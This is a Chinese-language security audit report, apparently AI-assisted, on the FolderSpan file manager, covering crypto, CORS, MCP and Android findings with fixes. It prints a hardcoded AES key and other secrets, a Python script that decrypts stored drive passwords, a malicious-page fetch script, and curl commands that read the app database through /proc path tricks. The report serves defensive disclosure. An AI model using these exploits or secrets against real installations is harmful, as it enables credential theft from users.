# FolderSpan 全仓安全审计报告

**目标**：本仓库（Kotlin Multiplatform 文件管理器，工作目录 `/home/webb/IdeaProjects/FileManager`）  
**方法**：`anthropic-cybersecurity-skills` 1.3.0（WSTG、目录穿越、MCP、OWASP API Top 10、MASTG、密码学审计）  
**日期**：2026-08-20  
**范围**：MCP HTTP、链接分享、设备 Raw TLS API、WebRTC CORS、路径边界、token/密码、Android 导出组件、密钥与 TLS。未对运行中的生产系统做破坏性测试。  
**PoC 用途**：授权本地复现；请只打你自己启动的实例。

| OWASP API / WSTG | 状态 | 最高严重级 | 摘要 |
|---|---|---|---|
| API8 安全配置错误 | 存在漏洞 | 高 | 设备 API CORS `*` + PNA；MCP 绑 0.0.0.0 |
| 密码学 | 存在漏洞 | 高 | 硬编码 AES 密钥；CBC 无 MAC |
| API4 资源消耗 | 存在漏洞 | 中 | 设备 connect 最长等待 600s |
| A01 访问控制 / 路径穿越 | 存在漏洞 | 高 | MCP 敏感路径仅词法匹配 |
| MCP Origin | 设计弱化 | 中 | 无 Origin 在 Host 校验后放行；`127.` 前缀把 `127.evil.com` 当 loopback |
| API1 BOLA / SQLi / 命令注入 | 未确认 | — | 路径规范化较严；SQLDelight 参数化 |

---

## 漏洞 1：硬编码 AES 密钥，发现载荷与网盘口令可离线解密

**ID**：CRYPTO-001  
**严重级**：高  
**OWASP**：A02 Cryptographic Failures  
**位置**：
- `core/src/commonMain/kotlin/com/folderspan/utils/SettingsUtils.kt:471,487-488`
- `core/src/jvmMain/kotlin/com/folderspan/utils/SymmetricCrypto.kt:22-43`
- `core/src/commonMain/kotlin/com/folderspan/utils/serializer/SocketDeviceSerializer.kt:45-64`
- `core/src/commonMain/kotlin/com/folderspan/ui/state/main/NetworkState.kt:227-245`

默认密钥写死为 `J83YldwkAf924SMxRbqhqBq3jaqwsO9x`。注释写 AES-256，实际是 SHA-256 后截成 16 字节（AES-128），CBC 无 MAC。JVM IV 用 `kotlin.random.Random`，不是 `SecureRandom`。同一套算法加密：

1. `/ping` 的 `SocketDevice` protobuf  
2. SQLite 里的网盘口令 / extras  
3. WebRTC 房间口令  

密钥随 APK/桌面二进制发布，加密只是混淆。

### 利用代码（离线解密网盘口令 / ping 载荷）

```python
#!/usr/bin/env python3
"""授权本地复现：用仓库默认密钥解开 SymmetricCrypto 密文。"""
import hashlib, base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7

DEFAULT_KEY = "J83YldwkAf924SMxRbqhqBq3jaqwsO9x"

def key_bytes(key=DEFAULT_KEY) -> bytes:
    return hashlib.sha256(key.encode("utf-8")).digest()[:16]

def decrypt(blob: bytes, key=DEFAULT_KEY) -> bytes:
    iv, ct = blob[:16], blob[16:]
    cipher = Cipher(algorithms.AES(key_bytes(key)), modes.CBC(iv))
    decryptor = cipher.decryptor()
    padded = decryptor.update(ct) + decryptor.finalize()
    unpad = PKCS7(128).unpadder()
    return unpad.update(padded) + unpad.finalize()

def decrypt_b64(s: str) -> bytes:
    return decrypt(base64.b64decode(s))

if __name__ == "__main__":
    import sys
    raw = sys.argv[1]
    data = base64.b64decode(raw) if not raw.startswith("\\x") else bytes.fromhex(raw)
    print(decrypt(data))
```

```sql
-- 桌面库路径因平台而异；Android 备份/root 后：
SELECT password, extras FROM NetworkDrive;
```

把 `password` 列交给上面的脚本即可得到 SMB/WebDAV/S3 明文口令。

**修复**：删除 `DEFAULT_KEY`；每安装生成随机密钥并放入平台密钥库；网盘口令用 SQLCipher 或 Keystore wrap；改 AES-GCM；IV 用 `SecureRandom`。

---

## 漏洞 3：设备 API CORS `*` + Private Network Access（默认无 Access Key）

**ID**：CORS-001  
**严重级**：高  
**OWASP API8**  
**位置**：
- `core/src/serverRouteMain/kotlin/com/folderspan/routes/RawHttpDispatcherSupport.kt:158-167,288-297`
- `core/src/serverRouteMain/kotlin/com/folderspan/routes/RawHttpApiDispatcher.kt:57-83`
- 测试锁定该行为：`RawHttpEncryptedPayloadTest.commonHeadersAllowBrowserDeviceApiCors`
- Access Key 默认关闭：`FileShareAccessKeyConfig.enabled = false`

所有非 WebRTC 设备 API：

```
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Accept, Authorization, Content-Type, X-FolderSpan-Key, ...
Access-Control-Allow-Private-Network: true
Access-Control-Max-Age: 86400
```

OPTIONS 预检**不校验 Access Key**（`RawHttpAccessKeyTest.corsPreflightBypassesAccessKeyAndAdvertisesFixedHeader`）。`/ping`、`/api/devices/connect` 无 Bearer。Chrome PNA 要求服务端明确允许私网；这里是主动允许。WebRTC 信令已按私网 Origin 回显，设备 API 却是通配符。

浏览器可读响应体。Token 不在 Cookie，但 **connect 成功后 token 在 protobuf 响应里**，页面脚本能拿走，再带 `Authorization` 打 `/api/files/*`。

### 利用代码（恶意网页 → 局域网设备）

```html
<script type="module">
  // 授权本地：把 TARGET 换成你自己的 FolderSpan 局域网地址
  const TARGET = "https://192.168.1.20:12040";

  async function ping() {
    const r = await fetch(`${TARGET}/ping`, {
      method: "POST",
      headers: {
        "Content-Type": "application/x-protobuf",
        "X-FolderSpan-Discovery": "true",
      },
      body: window.__PING_BODY, // 用漏洞 1 密钥在本地生成
    });
    console.log("cors", [...r.headers.entries()]);
    return new Uint8Array(await r.arrayBuffer());
  }

  async function connect(encryptedDeviceBody) {
    const r = await fetch(`${TARGET}/api/devices/connect`, {
      method: "POST",
      headers: { "Content-Type": "application/x-protobuf" },
      body: encryptedDeviceBody,
    });
    // 用户若在 600s 内点批准，响应里会有 token
    return new Uint8Array(await r.arrayBuffer());
  }

  ping().then(console.log);
</script>
```

```bash
# 确认 CORS / PNA 头（对本机实例）
curl -skI -X OPTIONS \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Private-Network: true" \
  https://127.0.0.1:12040/ping
```

**修复**：设备 API 与 WebRTC 一样按 Origin 回显，去掉 `*` 和默认 PNA；默认启用 Access Key；connect 不要把 token 交给不可信 Origin。

---

## 漏洞 4：MCP 对外绑定 `0.0.0.0`，缺 Origin 即放行

**ID**：MCP-001  
**严重级**：中高（有 token 则等同本机文件自动化）  
**位置**：
- `core/src/jvmMain/kotlin/com/folderspan/service/http/server/HttpPortSchemeSwitchingProxy.kt:21`  
  `ServerSocket(publicHttpPort)` 未指定地址 → `0.0.0.0`
- `core/src/jvmMain/kotlin/com/folderspan/service/mcp/http/McpHttpService.jvm.kt:35-44,98-99`
- `core/src/commonMain/kotlin/com/folderspan/service/mcp/http/McpHttpSecurityPolicy.kt:12-19`
- 测试：`McpSecurityAndAutomationTest.kt:61` 断言 LAN Host + `Origin=null` 通过

内部 HTTP/HTTPS 听 `127.0.0.1`，对外代理听全接口。广告 URL 含全部网卡 IP。`Origin` 为空直接 `return true`。浏览器带非 loopback Origin 会被拦；**curl / Python / MCP 客户端不带 Origin**。

另：`isLoopbackHost` 使用 `host.startsWith("127.")`。`127.0.0.2` 属于 `127.0.0.0/8`，本身是合法 loopback；缺陷是**字符串前缀**：`http://127.evil.com` 会被当成 loopback Origin。单独不够打 Bearer，但是 Origin 校验缺陷。

### 利用代码

```bash
# MCP 开启且 token 泄漏后（对本机/实验 LAN）
TOKEN='fmcp_<lookupId>_<secret>'
HOST='192.168.1.20:52137'

# 无 Origin，只要 Host 是广告地址
curl -sk \
  -H "Host: $HOST" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  --data '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' \
  "https://192.168.1.20:52137/mcp/stateless"

# Origin 绕过演示（策略层）
# Host=192.168.1.20 且 Origin=http://127.evil.com → isLoopbackHost("127.evil.com")==true
```

**修复**：`ServerSocket(port, backlog, InetAddress.getByName("127.0.0.1"))`；若确需 LAN，单独开关 + 强制 Origin/token。`isLoopbackHost` 只接受 `localhost` / `127.0.0.1/8` 解析后的 IP，不要字符串前缀。

---

## 漏洞 7：MCP 敏感路径仅词法匹配，`/proc` 与中间层符号链接可读应用库

**ID**：MCP-002  
**严重级**：高（持有 MCP token 即可读 `folderspan.db` / TLS 身份；结合 CRYPTO-001 可解网盘口令）  
**OWASP**：A01 Broken Access Control / API1  
**位置**：
- `core/src/commonMain/kotlin/com/folderspan/utils/SensitiveFileAccessPolicy.kt:6-9,71-101,154-157`（注释写明“不触碰文件系统”）
- `core/src/commonMain/kotlin/com/folderspan/service/mcp/file/LocalFileEndpointGateway.kt:152-166`（只拒绝**叶子**符号链接）
- `core/src/jvmMain/kotlin/com/folderspan/utils/FileUtils.jvm.kt:177-189,198-223`（`requireNotSymbolicLink` 只看叶子）
- `core/src/jvmMain/kotlin/com/folderspan/utils/SensitiveFileAccessPolicy.jvm.kt:5-10`（保护 `~/.local/share/FolderSpan`）
- 对比：设备角色 ACL 走 `PathUtils.isPathWithinRoot`，会逐段拒绝中间符号链接；MCP 本地网关**没有**走这条路径

`SensitiveFileAccessPolicy.classify` 用 `normalizePathForSecurityBoundary` 做词法规范化后与保护根做前缀比较，**不** `toRealPath()`。`rejectUnsafeLocalEntry` 只检查目标 inode 是否为符号链接。因此：

1. **`/proc/self/root/...`**：路径词法上不是 `~/.local/share/FolderSpan`；`/proc/self/root/.../folderspan.db` 叶子不是 symlink；Java `File` / Okio 跟随 `/proc` 视图读到真实库文件。本机探测：`/proc/self/root/home/<user>/.local/share/FolderSpan/folderspan.db` 存在且叶子 `is_symlink=false`。
2. **中间层目录符号链接**：`/tmp/x/link/folderspan.db` 且 `link → ~/.local/share/FolderSpan` 时，叶子不是 symlink，词法路径也不匹配保护根，读文件会跟随中间链接。

设备 API 的受限角色用 `isPathWithinRoot` 逐段检查，`/proc/self` 本身是 symlink，中间链接也会被拒。MCP `LocalFileEndpointGateway` 把词法策略当成唯一护栏，因此可绕过。

### 利用代码（授权本地；需已开启 MCP 且持有 token）

```bash
# 词法路径不落在 ~/.local/share/FolderSpan，但读到同一 inode
TOKEN='fmcp_<lookupId>_<secret>'
DB='/proc/self/root'"$HOME"'/.local/share/FolderSpan/folderspan.db'
HOST='127.0.0.1:52137'

curl -sk \
  -H "Host: $HOST" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  --data "$(jq -n --arg p "$DB" '{
    jsonrpc:"2.0", id:1, method:"tools/call",
    params:{
      name:"folderspan_file_read",
      arguments:{
        locator:{ protocol:"Local", path:$p },
        offset:0, length:4096, encoding:"base64"
      }
    }
  }')" \
  "https://$HOST/mcp/stateless"
```

```kotlin
// 与生产网关同一入口的最小复现（不走 HTTP）
val gateway = LocalFileEndpointGateway()
val lexical = "/proc/self/root" +
    System.getProperty("user.home") +
    "/.local/share/FolderSpan/folderspan.db"
val result = gateway.readRange(lexical, 0, 64)
check(result.isSuccess) { "词法策略应放行 /proc 视图" }
```

```bash
# 中间层符号链接（用户可写目录即可布置）
ln -s "$HOME/.local/share/FolderSpan" /tmp/fs-app
# 再把 MCP files_read 的 path 设为 /tmp/fs-app/folderspan.db
```

读出的 SQLite `NetworkDrive.password` 再用 CRYPTO-001 默认 AES 密钥离线解密。

**修复**：MCP 本地读写在策略通过后对路径做 `toRealPath(NOFOLLOW)` 或逐段 `isPathWithinRoot`；对解析后的真实路径再跑一遍 `SensitiveFileAccessPolicy`。禁止 `/proc`、`/dev`、`/sys` 等伪文件系统作为 files 根。不要只检查叶子 symlink。

---

## 漏洞 8：Android 信任用户 CA、允许明文，且允许备份

**ID**：MOBILE-001  
**严重级**：中  
**MASTG**  
**位置**：
- `app/androidApp/src/main/res/xml/network_security_config.xml:1-8`
- `app/androidApp/src/main/AndroidManifest.xml:39` `allowBackup=true`

全局 `cleartextTrafficPermitted=true`，并信任 `user` CA。`createNoProxyHttpClient` 走系统信任（WebDAV/S3/Pro），用户 CA 可 MITM。备份可导出未做 SQLCipher 的 `folderspan.db`，再用漏洞 1 解密口令。

```xml
<!-- 当前 -->
<base-config cleartextTrafficPermitted="true">
  <trust-anchors>
    <certificates src="system" />
    <certificates src="user" />
  </trust-anchors>
</base-config>
```

**修复**：生产去掉 user CA；默认禁明文（或仅 debug）；`allowBackup=false` 或排除 db/token。

---

## 漏洞 9：桌面 Preferences 明文存会话；Jasypt 口令写死

**ID**：STORE-001  
**严重级**：中  
**位置**：`core/src/jvmMain/kotlin/com/folderspan/Platform.jvm.kt:31-43`

```kotlin
encryptor.setPasswordCharArray("your password".toCharArray())
return PreferencesSettings(preferences)
```

Jasypt 只用于生成 `deviceId`。`PreferencesSettings` 把 Pro `auth.accessToken` / `auth.refreshToken`、Access Key 等明文写入 Java Preferences（Linux 多为 `~/.java/.userPrefs`）。iOS 侧同类问题是 NSUserDefaults 而非 Keychain。

```bash
# Linux 桌面
find ~/.java/.userPrefs -type f | xargs grep -l 'auth.accessToken\|fileShare.accessKey'
```

**修复**：桌面改凭据保管库/Keyring；iOS 改 Keychain；Android 已有 Tink 路径应保持。

---

## 漏洞 10：Pro API 请求签名密钥硬编码

**ID**：PRO-001  
**严重级**：中（若服务端把 HMAC 当“官方客户端”门禁则为高）  
**位置**：`proMain/kotlin/com/folderspan/pro/core/network/RequestSigningPlugin.kt:13-14`

```kotlin
internal const val PRO_API_APP_KEY = "desktop-app"
internal const val PRO_API_SIGNING_SECRET = "desktop-secret"
```

任何人都能按 `RequestSigner.sign()` 伪造 `X-Signature`。用户接口仍可能要 Bearer，但“仅官方包”类校验无效。

**修复**：不要在客户端放共享 HMAC；用用户 token / 每构建密钥 / 直接依赖 TLS+登录态。

---

## 漏洞 11：Git 跟踪 `server/keystore.p12`，口令 `changeit`

**ID**：SECRET-001  
**严重级**：中  
**位置**：`server/keystore.p12`（已被 git 跟踪）、`server/config.json:4-8`

```json
"tls": {
  "enabled": false,
  "keystorePath": "keystore.p12",
  "keystorePassword": "changeit",
  "privateKeyPassword": "changeit"
}
```

当前默认 TLS 关闭，但仓库里是可导入私钥。`.gitignore` 写了 `*.p12`，对已跟踪文件无效。

```bash
git show HEAD:server/keystore.p12 > /tmp/ks.p12
keytool -list -v -keystore /tmp/ks.p12 -storepass changeit
```

**修复**：`git rm --cached server/keystore.p12`，轮换证书，口令改密钥管理，不要提交私钥。

---

## 漏洞 12：设备 TLS 身份 PKCS12 口令硬编码

**ID**：TLS-002  
**严重级**：中  
**位置**：`DeviceTlsIdentity.android.kt:23` / `DeviceTlsIdentity.jvm.kt:23`

```kotlin
private const val PASSWORD = "folderspan-device-tls"
```

外层文件密钥可由 `deviceId + 路径` 派生。拿到身份文件 + deviceId（桌面 Preferences 明文）即可解开设备 TLS 私钥，伪造相同指纹，绕过已保存的 TOFU。

**修复**：PKCS12 口令每设备随机并进密钥库；KDF 加高熵盐，不要只用 deviceId。

---

## 已验证为相对安全 / 不作为漏洞

| 项 | 说明 |
|---|---|
| MCP token | SHA-256 存储 + 恒定时间比较 + `SecureRandom` |
| MCP `files` 路径 | `normalizeEndpointPath` 拒绝 `..`、`\0`、verbatim 前缀；**不**解析真实路径（见 MCP-002） |
| 敏感路径策略 | 词法挡住直接路径；`/proc` 与中间符号链接可绕过（见 MCP-002） |
| 链接分享 CORS | 仅同 host+port（但**不比 scheme**，见下） |
| 分享口令 | POST body；PBKDF2 恒定时间比较；按 IP 连续 5 次失败锁定 15 分钟并返回 429；客户端不再把口令放进 `pwd=` query |
| 设备发现 TLS | JVM/Android/iOS 仍走 CIO/Darwin，从握手叶子证书算 SHA-256；并发 ping 每槽独立客户端捕获，忽略 `/ping` 自报指纹；已批准设备仍对 `TrustedDeviceCertificateStore` 校验。首次连接为 TOFU |
| 链接分享 `/static/` | 拒绝 `.` / `..` / 空段；URL 解码后的 `%2e%2e`、`%2f` 同样 404；开发回退限制在 `composeResources/files/share-file/` |
| 分享 cookie | HttpOnly + SameSite=Lax；HTTPS 才 Secure |
| 分享 ticket | 一次性 `remove`，过期丢弃 |
| `sanitizeLinkShareRedirect` | 拒绝 `//`、`\`、控制字符 |
| 设备文件 API | `handleFile` 有 `requireAuth` |
| SQLDelight | 参数绑定，未见拼接查询 |
| ShizukuProvider exported | 系统权限 `INTERACT_ACROSS_USERS_FULL` |
| MainActivity SEND/VIEW | 文件管理器常规入口 |
| WebRTC CORS | 仅回显私网/loopback Origin |
| Access Key 比较 | 启用后走恒定时间 |

**残留硬化点（低）**：`LinkShareHttpHeaderPolicies.isSameOrigin` 只比 host+port，不比 scheme，HTTP 页面可对同端口 HTTPS 带凭证发 CORS（需混合内容/用户接受证书）。分享 CSP 对 `mitm.html` 放了 `unsafe-inline`。`style-src 'unsafe-inline'` 全局存在。

---

## 优先修复顺序

1. 删除硬编码 `DEFAULT_KEY`，发现/存储改独立密钥与 AEAD。
2. 设备 API 收紧 CORS，默认开 Access Key。
3. MCP 代理绑 loopback；修 `127.` 前缀；本地 files 对真实路径再跑敏感策略，拒绝 `/proc` 与中间符号链接。
4. Android 网络安全配置与备份；桌面/iOS 会话进密钥库。
5. 轮换并移出 `server/keystore.p12`；设备 PKCS12 口令随机化。

链接分享口令限速、`/static/` 路径穿越，以及设备发现按握手证书钉扎已修复。需要的话可按上述顺序继续提修复 PR。
